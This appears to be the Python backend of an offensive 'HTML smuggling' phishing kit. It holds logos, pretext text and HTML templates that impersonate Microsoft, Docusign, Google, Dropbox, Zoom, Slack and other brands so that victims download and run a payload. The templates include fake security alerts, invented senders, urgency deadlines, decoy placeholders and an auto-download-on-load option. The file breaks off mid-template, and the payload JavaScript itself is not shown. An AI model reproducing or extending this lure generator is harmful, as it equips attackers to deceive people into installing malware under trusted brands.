"""
SmuggleMyPayload Backend
"""

import os, re, random, string, datetime, base64, json, struct


def encode_image(path):
    ext = os.path.splitext(path)[1].lower()
    mime_map = {
        '.png': 'image/png', '.jpg': 'image/jpeg', '.jpeg': 'image/jpeg',
        '.gif': 'image/gif', '.svg': 'image/svg+xml', '.webp': 'image/webp',
        '.ico': 'image/x-icon',
    }
    mime = mime_map.get(ext, 'image/png')
    with open(path, 'rb') as f:
        data = base64.b64encode(f.read()).decode('ascii')
    return f'data:{mime};base64,{data}'


LOGO_HEIGHT = {
    '1': 24, '2': 28, '3': 20, '4': 44, '5': 20, '6': 21,
    '7': 24, '8': 24, '9': 28, '10': 24, '11': 24,
}

DEFAULT_LOGOS = {
    '1': (
        '<svg width="108" height="24" viewBox="0 0 108 24" xmlns="http://www.w3.org/2000/svg">'
        '<rect x="0" y="0" width="10.5" height="10.5" fill="#f25022"/>'
        '<rect x="11.5" y="0" width="10.5" height="10.5" fill="#7fba00"/>'
        '<rect x="0" y="11.5" width="10.5" height="10.5" fill="#00a4ef"/>'
        '<rect x="11.5" y="11.5" width="10.5" height="10.5" fill="#ffb900"/>'
        '<text x="27" y="17" fill="#737373" font-family="\'Segoe UI\',Helvetica,Arial,sans-serif" '
        'font-size="15" font-weight="400">Microsoft</text></svg>'
    ),
    '2': (
        '<svg width="140" height="30" viewBox="0 0 140 30" xmlns="http://www.w3.org/2000/svg">'
        '<g transform="translate(2,3) scale(0.95)">'
        '<path d="M9.517 3.31h4.966v6.621h3.31L12 16.552 6.207 9.931h3.31V3.31z'
        'M0 19.034h24v1.655H0v-1.655z" fill="#4C00FF"/></g>'
        '<text x="30" y="21" fill="#130032" font-family="Helvetica,Arial,sans-serif" '
        'font-size="18" font-weight="700">Docusign</text></svg>'
    ),
    '3': (
        '<svg width="20" height="20" viewBox="0 0 22 22" xmlns="http://www.w3.org/2000/svg">'
        '<rect x="0" y="0" width="10" height="10" fill="#fff"/>'
        '<rect x="11" y="0" width="10" height="10" fill="#fff"/>'
        '<rect x="0" y="11" width="10" height="10" fill="#fff"/>'
        '<rect x="11" y="11" width="10" height="10" fill="#fff"/></svg>'
    ),
    '4': (
        '<svg width="52" height="36" viewBox="0 0 24 24" xmlns="http://www.w3.org/2000/svg">'
        '<path d="M19.453 9.95q.961.058 1.787.468.826.41 1.442 1.066.615.657.966'
        ' 1.512.352.856.352 1.816 0 1.008-.387 1.893-.386.885-1.049 1.547-.662.662'
        '-1.546 1.049-.885.387-1.893.387H6q-1.242 0-2.332-.475-1.09-.475-1.904-1.29'
        '-.815-.814-1.29-1.903Q0 14.93 0 13.688q0-.985.31-1.887.311-.903.862-1.658'
        '.55-.756 1.324-1.325.774-.568 1.711-.861.434-.129.85-.187.416-.06.861-.082h.012'
        'q.515-.786 1.207-1.413.691-.627 1.5-1.066.808-.44 1.705-.668.896-.229 1.845'
        '-.229 1.278 0 2.456.417 1.177.416 2.144 1.16.967.744 1.658 1.78.692 1.038'
        ' 1.008 2.28zm-7.265-4.137q-1.325 0-2.52.544-1.195.545-2.04 1.565.446.117'
        '.85.299.405.181.792.416l4.78 2.86 2.731-1.15q.27-.117.545-.204.276-.088'
        '.58-.147-.293-.937-.855-1.705-.563-.768-1.319-1.318-.755-.551-1.658-.856'
        '-.902-.304-1.886-.304zM2.414 16.395l9.914-4.184-3.832-2.297q-.586-.351-1.23'
        '-.539-.645-.188-1.325-.188-.914 0-1.722.364-.809.363-1.412.978-.604.616-.955'
        ' 1.436-.352.82-.352 1.723 0 .703.234 1.423.235.721.68 1.284zm16.711 1.793q.563'
        ' 0 1.078-.176.516-.176.961-.516l-7.23-4.324-10.301 4.336q.527.328 1.13.504'
        '.604.175 1.237.175zm3.012-1.852q.363-.727.363-1.523 0-.774-.293-1.407t-.791'
        '-1.072q-.498-.44-1.166-.68-.668-.24-1.406-.24-.422 0-.838.1t-.815.252q-.398'
        '.152-.785.334-.386.181-.761.345Z" fill="#0078d4"/></svg>'
    ),
    '5': (
        '<svg width="20" height="20" viewBox="0 0 22 22" xmlns="http://www.w3.org/2000/svg">'
        '<rect x="0" y="0" width="10" height="10" fill="#f25022"/>'
        '<rect x="11" y="0" width="10" height="10" fill="#7fba00"/>'
        '<rect x="0" y="11" width="10" height="10" fill="#00a4ef"/>'
        '<rect x="11" y="11" width="10" height="10" fill="#ffb900"/></svg>'
    ),
    '6': (
        '<svg width="84" height="21" viewBox="0 0 84 21" xmlns="http://www.w3.org/2000/svg">'
        '<rect x="0" y="0" width="21" height="21" rx="2" fill="rgba(255,255,255,0.15)"/>'
        '<text x="4" y="16.5" fill="#fff" font-family="\'Segoe UI\',Arial,sans-serif" '
        'font-size="15" font-weight="800">in</text>'
        '<text x="26" y="15.5" fill="#fff" font-family="-apple-system,system-ui,\'Segoe UI\','
        'Roboto,sans-serif" font-size="16" font-weight="600">LinkedIn</text></svg>'
    ),
    '7': (
        '<svg width="90" height="24" viewBox="0 0 90 24" xmlns="http://www.w3.org/2000/svg">'
        '<path d="M12 0C5.372 0 0 5.373 0 12s5.372 12 12 12 12-5.373 12-12S18.628 0 12 0z" fill="#fff"/>'
        '<path d="M17.2 9.4l-1.6-1.6c-.2-.2-.5-.2-.7 0L10 12.7l-1.9-1.9c-.2-.2-.5-.2-.7 0L5.8 12.4c-.2.2-.2.5 0 .7l3.8 3.8c.2.2.5.2.7 0l6.9-6.9c.2-.1.2-.4 0-.6z" fill="#4285F4"/>'
        '<text x="27" y="17" fill="#5f6368" font-family="\'Google Sans\',Roboto,Arial,sans-serif" '
        'font-size="14" font-weight="500">Google</text></svg>'
    ),
    '8': (
        '<svg width="110" height="24" viewBox="0 0 110 24" xmlns="http://www.w3.org/2000/svg">'
        '<path d="M6 2l6 6-6 6-6-6 6-6z" transform="translate(2,4) scale(1.3)" fill="#0061FF"/>'
        '<text x="24" y="17" fill="#1e1919" font-family="-apple-system,system-ui,\'Segoe UI\',sans-serif" '
        'font-size="15" font-weight="600">Dropbox</text></svg>'
    ),
    '9': (
        '<svg width="120" height="28" viewBox="0 0 120 28" xmlns="http://www.w3.org/2000/svg">'
        '<circle cx="14" cy="14" r="12" fill="#409FFF"/>'
        '<path d="M9 11h10M9 14h10M9 17h6" stroke="#fff" stroke-width="1.8" stroke-linecap="round"/>'
        '<text x="30" y="19" fill="#333" font-family="-apple-system,system-ui,sans-serif" '
        'font-size="15" font-weight="600">WeTransfer</text></svg>'
    ),
    '10': (
        '<svg width="80" height="24" viewBox="0 0 80 24" xmlns="http://www.w3.org/2000/svg">'
        '<circle cx="12" cy="12" r="11" fill="#2D8CFF"/>'
        '<path d="M7 9.5a1 1 0 011-1h8a1 1 0 011 1v5a1 1 0 01-1 1H8a1 1 0 01-1-1v-5z" fill="#fff"/>'
        '<path d="M17 10.5l3-1.5v6l-3-1.5" fill="#fff"/>'
        '<text x="27" y="17" fill="#0B5CFF" font-family="-apple-system,system-ui,\'Segoe UI\',sans-serif" '
        'font-size="15" font-weight="700">Zoom</text></svg>'
    ),
    '11': (
        '<svg width="80" height="24" viewBox="0 0 80 24" xmlns="http://www.w3.org/2000/svg">'
        '<rect x="1" y="1" width="22" height="22" rx="5" fill="#4A154B"/>'
        '<path d="M8.5 15.5c0 .83-.67 1.5-1.5 1.5s-1.5-.67-1.5-1.5.67-1.5 1.5-1.5h1.5v1.5zm.75 0'
        'c0-.83.67-1.5 1.5-1.5s1.5.67 1.5 1.5v3.75c0 .83-.67 1.5-1.5 1.5s-1.5-.67-1.5-1.5v-3.75z'
        'M10.75 8.5c-.83 0-1.5-.67-1.5-1.5s.67-1.5 1.5-1.5 1.5.67 1.5 1.5v1.5h-1.5zm0 .75'
        'c.83 0 1.5.67 1.5 1.5s-.67 1.5-1.5 1.5H7c-.83 0-1.5-.67-1.5-1.5s.67-1.5 1.5-1.5h3.75z'
        'M17.5 10.75c0-.83.67-1.5 1.5-1.5s1.5.67 1.5 1.5-.67 1.5-1.5 1.5h-1.5v-1.5zm-.75 0'
        'c0 .83-.67 1.5-1.5 1.5s-1.5-.67-1.5-1.5V7c0-.83.67-1.5 1.5-1.5s1.5.67 1.5 1.5v3.75z'
        'M15.25 17.5c.83 0 1.5.67 1.5 1.5s-.67 1.5-1.5 1.5-1.5-.67-1.5-1.5v-1.5h1.5zm0-.75'
        'c-.83 0-1.5-.67-1.5-1.5s.67-1.5 1.5-1.5H19c.83 0 1.5.67 1.5 1.5s-.67 1.5-1.5 1.5h-3.75z" '
        'fill="#fff" transform="scale(0.72) translate(1.5,1)"/>'
        '<text x="27" y="17" fill="#1d1c1d" font-family="Lato,-apple-system,system-ui,sans-serif" '
        'font-size="15" font-weight="700">Slack</text></svg>'
    ),
}


TEMPLATES = {
    '1': 'Microsoft 365 — Security Update',
    '2': 'Docusign — Document Ready',
    '3': 'SharePoint — File Shared',
    '4': 'OneDrive — Secure Download',
    '5': 'Azure Portal — Security Alert',
    '6': 'LinkedIn — Shared Document',
    '7': 'Google Drive — File Shared',
    '8': 'Dropbox — File Transfer',
    '9': 'WeTransfer — Download Ready',
    '10': 'Zoom — Recording Available',
    '11': 'Slack — Shared File',
    '12': 'Custom',
}

METHODS = {
    '1': 'Click-to-download (button trigger)',
    '2': 'Auto-download on page load',
}

DEFAULT_OUTPUT = {
    '1': 'mfa_update.html', '2': 'docusign_review.html',
    '3': 'sharepoint_share.html', '4': 'onedrive_download.html',
    '5': 'azure_security.html', '6': 'linkedin_shared.html',
    '7': 'gdrive_share.html', '8': 'dropbox_transfer.html',
    '9': 'wetransfer_download.html', '10': 'zoom_recording.html',
    '11': 'slack_file.html', '12': 'custom_lure.html',
}

STYLES = {
    '1': {
        'title': 'Microsoft — Security Update Required',
        'heading': 'Action Required: Update Security Configuration',
        'body': (
            'Your organization has enabled enhanced security policies that '
            'require an update to your multi-factor authentication configuration. '
            'To maintain uninterrupted access to Microsoft 365 services, please '
            'download and run the configuration utility below.'
        ),
        'btn_text': 'Download Configuration Tool',
        'accent': '#0078d4',
        'footer': 'Microsoft Corporation',
    },
    '2': {
        'title': 'Docusign — Review Document',
        'heading': 'A document has been shared with you',
        'body': (
            'You have a new document waiting for your review. '
            'Please download the secure viewer below to access the '
            'full document and any attachments.'
        ),
        'btn_text': 'DOWNLOAD DOCUMENT',
        'accent': '#4C00FF',
        'accent2': '#4C00FF',
        'footer': 'Docusign, Inc.',
    },
    '3': {
        'title': 'SharePoint — File Shared With You',
        'heading': 'A file has been shared with you',
        'body': (
            'You have a new file available for download. This file was shared '
            'through your organization\'s SharePoint. Download it to your '
            'device to view the contents.'
        ),
        'btn_text': 'Download',
        'accent': '#038387',
        'footer': 'Microsoft SharePoint',
    },
    '4': {
        'title': 'OneDrive — Secure Download',
        'heading': 'Your file is ready to download',
        'body': (
            'A file has been securely shared with you via OneDrive. '
            'This download link will expire in 24 hours. '
            'Please download the file to your device before it expires.'
        ),
        'btn_text': 'Download Now',
        'accent': '#0078d4',
        'footer': 'Microsoft OneDrive',
    },
    '5': {
        'title': 'Azure Portal — Security Alert',
        'heading': 'Security Alert: Immediate Action Required',
        'body': (
            'Microsoft Defender for Cloud has detected suspicious activity '
            'associated with your subscription. Download and run the '
            'remediation tool to resolve the security findings.'
        ),
        'btn_text': 'Download Remediation Tool',
        'accent': '#0078d4',
        'footer': 'Microsoft Azure',
    },
    '6': {
        'title': 'LinkedIn — Shared Document',
        'heading': 'shared a document with you',
        'body': (
            'This document was shared through LinkedIn\'s secure document '
            'sharing. Download to review the full contents.'
        ),
        'btn_text': 'Download Document',
        'accent': '#0a66c2',
        'sender_name': 'Sarah Chen',
        'sender_title': 'Senior Talent Acquisition · Northrop Grumman',
        'sender_initials': 'SC',
        'footer': 'LinkedIn Corporation',
    },
    '7': {
        'title': 'Google Drive — File Shared',
        'heading': 'has shared a file with you',
        'body': (
            'The owner has granted you access to view and download this file. '
            'Click below to download it to your device.'
        ),
        'btn_text': 'Download',
        'accent': '#1a73e8',
        'sharer_name': 'David Park',
        'sharer_email': 'd.park@company.com',
        'footer': 'Google LLC',
    },
    '8': {
        'title': 'Dropbox — File Transfer',
        'heading': 'sent you a file',
        'body': (
            'This file was shared with you using Dropbox Transfer. '
            'Download it before the link expires.'
        ),
        'btn_text': 'Download file',
        'accent': '#0061FF',
        'sharer_name': 'Jordan Miller',
        'sharer_email': 'j.miller@company.com',
        'footer': 'Dropbox, Inc.',
    },
    '9': {
        'title': 'WeTransfer — Download Ready',
        'heading': 'sent you some files',
        'body': '',
        'btn_text': 'Download',
        'accent': '#409FFF',
        'sharer_name': 'Alex Thompson',
        'sharer_email': 'a.thompson@company.com',
        'footer': 'WeTransfer BV',
    },
    '10': {
        'title': 'Zoom — Cloud Recording Available',
        'heading': 'Your cloud recording is ready',
        'body': (
            'The recording from your recent meeting is now available. '
            'Download it to your device before it expires in 30 days.'
        ),
        'btn_text': 'Download Recording',
        'accent': '#2D8CFF',
        'meeting_topic': 'Q4 Strategy Review',
        'meeting_date': '',
        'meeting_duration': '47 min',
        'footer': 'Zoom Video Communications, Inc.',
    },
    '11': {
        'title': 'Slack — Shared File',
        'heading': 'shared a file in',
        'body': (
            'Download this file to your device to view its contents.'
        ),
        'btn_text': 'Download',
        'accent': '#4A154B',
        'sharer_name': 'Maya Singh',
        'channel_name': '#project-updates',
        'footer': 'Slack Technologies, LLC',
    },
}


MS365_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,-apple-system,Helvetica,Arial,sans-serif;background:#f5f5f5;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:4px;padding:44px;max-width:520px;width:100%;box-shadow:0 2px 6px rgba(0,0,0,.1)}
.logo{display:flex;align-items:center;margin-bottom:32px}
.divider{height:1px;background:#e8e8e8;margin:0 0 28px}
h1{font-size:20px;font-weight:600;color:#242424;margin-bottom:16px;line-height:1.4}
p{font-size:14px;color:#616161;line-height:1.7;margin-bottom:14px}
.deadline{font-size:13px;color:#c50f1f;font-weight:600;margin-bottom:24px}
.btn{display:inline-block;padding:10px 24px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:600;border:none;border-radius:4px;cursor:pointer;font-family:inherit;transition:background .15s}
.btn:hover{filter:brightness(0.9)}
.bar{height:3px;background:#e8e8e8;border-radius:2px;margin-top:20px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#616161;margin-top:8px;min-height:16px;display:none}
.footer{margin-top:36px;font-size:11px;color:#8a8886;text-align:center;line-height:2}
.footer a{color:__ACCENT__;text-decoration:none}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="logo">__BRAND_LOGO__</div>
  <div class="divider"></div>
  <h1>__HEADING__</h1>
  <div style="display:flex;align-items:center;gap:10px;padding:12px 14px;background:#f5f5f5;border-radius:4px;margin-bottom:16px">
    <svg width="16" height="16" viewBox="0 0 16 16" fill="__ACCENT__"><path d="M4 1h5l4 4v9a1 1 0 01-1 1H4a1 1 0 01-1-1V2a1 1 0 011-1z"/></svg>
    <div><div style="font-size:13px;font-weight:600;color:#242424">__FILENAME__</div><div style="font-size:11px;color:#8e8e8e">__FILESIZE__Secure document</div></div>
  </div>
  __EXTRA_FILES__
  <p>__BODY__</p>
  <p class="deadline">Required by: __DEADLINE__ <span id="cdown"></span></p>
  <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
  <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
  <div class="msg" id="msg"></div>
</div>
<div class="footer">
  &copy; __YEAR__ __FOOTER__<br>
  <a href="#">Privacy</a> &middot; <a href="#">Terms</a>
</div>
<script>
__ENV_CHECK__
__JS__
__COUNTDOWN_JS__
</script>
</body>
</html>'''


DOCUSIGN_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:Helvetica,Arial,sans-serif;background:#f8f3f0;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.top-bar{background:__ACCENT__;height:4px;width:100%;max-width:560px;border-radius:4px 4px 0 0}
.card{background:#fff;border-radius:0 0 6px 6px;padding:40px 44px;max-width:560px;width:100%;box-shadow:0 2px 8px rgba(0,0,0,.08)}
.logo{display:flex;align-items:center;margin-bottom:28px}
h1{font-size:22px;font-weight:600;color:#130032;margin-bottom:14px;line-height:1.3}
.meta{font-size:12px;color:#8e8e8e;margin-bottom:16px}
.doc-row{display:flex;align-items:center;gap:14px;padding:14px 18px;background:#fafafa;border:1px solid #e8e8e8;border-radius:8px;margin-bottom:18px}
.doc-icon{width:40px;height:40px;border-radius:6px;background:#c7372f;color:#fff;display:flex;align-items:center;justify-content:center;font-size:12px;font-weight:800}
.doc-name{font-size:14px;font-weight:500;color:#130032}
.doc-meta{font-size:12px;color:#8e8e8e;margin-top:2px}
p{font-size:14px;color:#555;line-height:1.6;margin-bottom:18px}
.btn{display:inline-block;padding:12px 28px;background:__ACCENT2__;color:#fff;font-size:15px;font-weight:700;border:none;border-radius:4px;cursor:pointer;font-family:inherit;text-transform:uppercase;letter-spacing:.5px}
.btn:hover{filter:brightness(0.9)}
.bar{height:3px;background:#e8e8e8;border-radius:2px;margin-top:20px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#666;margin-top:8px;min-height:16px;display:none}
.footer{margin-top:32px;font-size:11px;color:#999;text-align:center;line-height:2}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="top-bar"></div>
<div class="card">
  <div class="logo">__BRAND_LOGO__</div>
  <h1>__HEADING__</h1>
  <div class="meta">Sent: __TIMESTAMP__</div>
  <div class="doc-row">
    <div class="doc-icon">PDF</div>
    <div>
      <div class="doc-name">__FILENAME__</div>
      <div class="doc-meta">Secure document &middot; __FILESIZE__Ready for review</div>
    </div>
  </div>
  __EXTRA_FILES__
  <p>__BODY__</p>
  <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
  <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
  <div class="msg" id="msg"></div>
</div>
<div class="footer">
  &copy; __YEAR__ __FOOTER__<br>
  221 Main St, Suite 1000, San Francisco, CA 94105
</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


SHAREPOINT_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,-apple-system,Helvetica,Arial,sans-serif;background:#f3f2f1;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:4px;max-width:520px;width:100%;box-shadow:0 2px 6px rgba(0,0,0,.1);overflow:hidden}
.header{background:__ACCENT__;padding:18px 32px;display:flex;align-items:center;gap:12px}
.header svg{flex-shrink:0}
.header-text{color:#fff;font-size:15px;font-weight:600}
.content{padding:32px}
.sender{display:flex;gap:14px;margin-bottom:22px}
.avatar{width:44px;height:44px;border-radius:50%;background:__ACCENT__;color:#fff;display:flex;align-items:center;justify-content:center;font-size:16px;font-weight:600;flex-shrink:0}
.sender-name{font-size:14px;font-weight:600;color:#323130}
.sender-sub{font-size:12px;color:#8a8886;margin-top:2px}
.file-card{display:flex;align-items:center;gap:14px;padding:14px;background:#faf9f8;border:1px solid #edebe9;border-radius:4px;margin-bottom:20px}
.file-icon{width:40px;height:40px;border-radius:4px;background:#217346;display:flex;align-items:center;justify-content:center}
.file-icon svg{width:20px;height:20px}
.file-name{font-size:14px;font-weight:500;color:#323130}
.file-meta{font-size:12px;color:#8a8886;margin-top:2px}
p{font-size:14px;color:#605e5c;line-height:1.7;margin-bottom:20px}
.btn{display:inline-block;padding:10px 24px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:600;border:none;border-radius:4px;cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(0.9)}
.bar{height:3px;background:#edebe9;border-radius:2px;margin-top:18px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#8a8886;margin-top:8px;min-height:16px;display:none}
.footer{padding:20px 32px;border-top:1px solid #edebe9;font-size:11px;color:#a19f9d;text-align:center}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="header">
    __BRAND_LOGO__
    <span class="header-text">SharePoint</span>
  </div>
  <div class="content">
    <div class="sender">
      <div class="avatar">IT</div>
      <div>
        <div class="sender-name">IT Department</div>
        <div class="sender-sub">via SharePoint &middot; __TIMESTAMP__</div>
      </div>
    </div>
    <div class="file-card">
      <div class="file-icon">
        <svg viewBox="0 0 20 20" fill="#fff"><path d="M4 2h8l4 4v12a1 1 0 01-1 1H4a1 1 0 01-1-1V3a1 1 0 011-1z"/><path d="M12 2v4h4" fill="none" stroke="#217346" stroke-width="1"/></svg>
      </div>
      <div>
        <div class="file-name">__FILENAME__</div>
        <div class="file-meta">__FILESIZE__Shared with you &middot; Organization access</div>
      </div>
    </div>
    __EXTRA_FILES__
    <p>__BODY__</p>
    <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
    <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
    <div class="msg" id="msg"></div>
  </div>
  <div class="footer">&copy; __YEAR__ __FOOTER__</div>
</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


ONEDRIVE_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,-apple-system,Helvetica,Arial,sans-serif;background:#f5f5f5;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:6px;padding:44px;max-width:500px;width:100%;box-shadow:0 2px 8px rgba(0,0,0,.08);text-align:center}
.cloud{margin:0 auto 28px}
h1{font-size:20px;font-weight:600;color:#242424;margin-bottom:12px}
.file-info{display:inline-flex;align-items:center;gap:8px;padding:10px 18px;background:#f0f6ff;border-radius:20px;margin-bottom:14px;font-size:13px;color:#0078d4;font-weight:500}
p{font-size:14px;color:#616161;line-height:1.7;margin-bottom:8px}
.expire{font-size:12px;color:#c50f1f;font-weight:500;margin-bottom:24px}
.btn{display:inline-block;padding:12px 32px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:600;border:none;border-radius:4px;cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(0.9)}
.bar{height:3px;background:#e8e8e8;border-radius:2px;margin-top:20px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#616161;margin-top:8px;min-height:16px;display:none}
.footer{margin-top:36px;font-size:11px;color:#8a8886;text-align:center;line-height:2}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="cloud">__BRAND_LOGO__</div>
  <h1>__HEADING__</h1>
  <div class="file-info">
    <svg width="14" height="14" viewBox="0 0 14 14" fill="__ACCENT__"><path d="M3 1h5l3 3v8a1 1 0 01-1 1H3a1 1 0 01-1-1V2a1 1 0 011-1z"/></svg>
    __FILENAME__ __FILESIZE_BADGE__
  </div>
  <p>__BODY__</p>
  <p class="expire">Link expires: __DEADLINE__ <span id="cdown"></span></p>
  <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
  <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
  <div class="msg" id="msg"></div>
</div>
<div class="footer">
  &copy; __YEAR__ __FOOTER__<br>
  <a href="#" style="color:__ACCENT__;text-decoration:none">Privacy</a> &middot; <a href="#" style="color:__ACCENT__;text-decoration:none">Terms</a>
</div>
<script>
__ENV_CHECK__
__JS__
__COUNTDOWN_JS__
</script>
</body>
</html>'''


AZURE_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,-apple-system,Helvetica,Arial,sans-serif;background:#1b1b1b;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px;color:#e0e0e0}
.card{background:#2d2d2d;border-radius:4px;padding:40px;max-width:540px;width:100%;border-left:3px solid #f03a17;box-shadow:0 4px 12px rgba(0,0,0,.3)}
.top{display:flex;align-items:center;gap:10px;margin-bottom:24px}
.top svg{flex-shrink:0}
.top-text{font-size:13px;color:#999;text-transform:uppercase;letter-spacing:.8px;font-weight:600}
.alert-badge{display:inline-flex;align-items:center;gap:6px;background:rgba(240,58,23,.15);color:#f03a17;font-size:12px;font-weight:600;padding:6px 12px;border-radius:3px;margin-bottom:20px}
h1{font-size:18px;font-weight:600;color:#f5f5f5;margin-bottom:14px;line-height:1.5}
p{font-size:14px;color:#b0b0b0;line-height:1.7;margin-bottom:16px}
.meta{font-size:12px;color:#777;margin-bottom:20px}
.btn{display:inline-block;padding:10px 24px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:600;border:none;border-radius:4px;cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(1.1)}
.bar{height:3px;background:#404040;border-radius:2px;margin-top:20px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#999;margin-top:8px;min-height:16px;display:none}
.footer{margin-top:32px;font-size:11px;color:#555;text-align:center;line-height:2}
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="top">
    __BRAND_LOGO__
    <span class="top-text">Microsoft Defender for Cloud</span>
  </div>
  <div class="alert-badge">
    <svg width="14" height="14" viewBox="0 0 14 14" fill="none"><path d="M7 1L1 13h12L7 1z" stroke="#f03a17" stroke-width="1.5"/><path d="M7 5v3M7 10v.5" stroke="#f03a17" stroke-width="1.5" stroke-linecap="round"/></svg>
    HIGH SEVERITY
  </div>
  <h1>__HEADING__</h1>
  <p>__BODY__</p>
  <div class="meta">Alert ID: AZ-__ALERTID__ &middot; __TIMESTAMP__ UTC</div>
  <button class="btn" id="btn" onclick="__FN__()">__BTN__</button>
  <div class="bar" id="bar"><div class="fill" id="fill"></div></div>
  <div class="msg" id="msg"></div>
</div>
<div class="footer">&copy; __YEAR__ __FOOTER__</div>
<script>
__ENV_CHECK__
__JS__
</script>
</body>
</html>'''


LINKEDIN_HTML = '''<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>__TITLE__</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,system-ui,'Segoe UI',Roboto,'Helvetica Neue',Ubuntu,sans-serif;background:#f3f2ef;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;padding:20px}
.card{background:#fff;border-radius:8px;max-width:540px;width:100%;box-shadow:0 0 0 1px rgba(0,0,0,.08),0 2px 4px rgba(0,0,0,.08);overflow:hidden}
.header{background:__ACCENT__;padding:16px 28px;display:flex;align-items:center}
.content{padding:28px}
.sender{display:flex;gap:14px;margin-bottom:22px}
.avatar{width:52px;height:52px;border-radius:50%;background:__ACCENT__;color:#fff;display:flex;align-items:center;justify-content:center;font-size:18px;font-weight:600;flex-shrink:0}
.sender-name{font-size:15px;font-weight:600;color:#191919}
.sender-title{font-size:13px;color:#666;margin-top:3px;line-height:1.4}
.shared-text{font-size:14px;color:#191919;margin-bottom:18px}
.shared-text strong{font-weight:600}
.doc-card{display:flex;align-items:center;gap:14px;padding:16px;background:#f9f9f9;border:1px solid #e8e8e8;border-radius:8px;margin-bottom:20px}
.doc-icon{width:42px;height:42px;background:#c7372f;border-radius:6px;color:#fff;display:flex;align-items:center;justify-content:center;font-size:12px;font-weight:800;flex-shrink:0}
.doc-name{font-size:14px;font-weight:500;color:#191919}
.doc-meta{font-size:12px;color:#888;margin-top:3px}
p{font-size:14px;color:#666;line-height:1.6;margin-bottom:20px}
.btn{display:inline-block;padding:10px 24px;background:__ACCENT__;color:#fff;font-size:14px;font-weight:600;border:none;border-radius:20px;cursor:pointer;font-family:inherit}
.btn:hover{filter:brightness(0.9)}
.bar{height:3px;background:#e8e8e8;border-radius:2px;margin-top:18px;display:none;overflow:hidden}
.fill{height:100%;background:__ACCENT__;width:0;border-radius:2px;transition:width .4s ease}
.msg{font-size:12px;color:#666;margin-top:8px;min-height:16px;display:none}
.footer-wrap{padding:20px 28px;border-top:1px solid #e8e8e8}
.footer{font-size:11px;color:#999;text-align:center;line-height:2}
.footer a{color:__ACCENT__;text-decoration:none}
__DARK_STYLES__
</style>
</head>
<body>
__DECOYS__
<div class="card">
  <div class="header">__BRAND_LOGO__</div>
  <div class="content">
    <div class="sender">
      <div class="avatar">__INITIALS__</div>
      <div>
        <div class="sender-name">__SENDER__</div>
        <div class="sender-title">__SENDER_TITLE__</div>
      </div>
    </div>
    <div class="shared-text"><strong>__SENDER_FIRST__</strong> __HEADING__</div>
    <div class="doc-card">
      <div class="doc-icon">PDF</div>
      <div>
        <div class="doc-name">__FILENAME__</div>
        <div class="doc-meta">PDF &middot; __FILESIZE__Shared securely via LinkedIn</div>
